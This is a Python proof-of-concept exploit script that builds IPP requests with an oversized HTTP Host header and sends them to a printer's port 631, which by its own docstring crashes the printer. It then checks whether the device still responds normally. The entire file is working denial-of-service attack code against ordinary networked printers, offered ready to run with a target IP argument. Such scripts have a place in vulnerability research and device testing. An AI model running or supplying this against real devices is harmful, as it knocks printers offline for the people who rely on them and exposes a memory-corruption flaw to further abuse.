#!/usr/bin/env python3
"""IPP Host overflow. Usage: host-overflow.py PRINTER_IP [SIZE ...]  (crashes the printer)"""
import socket
import struct
import sys
import time

ip = sys.argv[1]
sizes = [int(x) for x in sys.argv[2:]] or [400, 250]


def attr(tag, name, value):
    return bytes([tag]) + struct.pack(">H", len(name)) + name + struct.pack(">H", len(value)) + value


body = (b"\x02\x00\x00\x0b" + struct.pack(">I", 1) + b"\x01"
        + attr(0x47, b"attributes-charset", b"utf-8")
        + attr(0x48, b"attributes-natural-language", b"en")
        + attr(0x45, b"printer-uri", f"ipp://{ip}/ipp/print".encode())
        + attr(0x44, b"requested-attributes", b"printer-uri-supported") + b"\x03")


def ipp(host):
    req = (b"POST /ipp/print HTTP/1.1\r\nHost: " + host + b"\r\nConnection: close\r\n"
           b"Content-Type: application/ipp\r\nContent-Length: " + str(len(body)).encode()
           + b"\r\n\r\n" + body)
    try:
        s = socket.create_connection((ip, 631), timeout=10)
        s.sendall(req)
        reply = b""
        try:
            while chunk := s.recv(4096):
                reply += chunk
        except socket.timeout:
            pass
        s.close()
        return f"{len(reply)} bytes"
    except OSError as e:
        return type(e).__name__


for n in sizes:
    print(f"Host {n}:", ipp(b"A" * n))
    time.sleep(3)
print("normal:", ipp(f"{ip}:631".encode()))
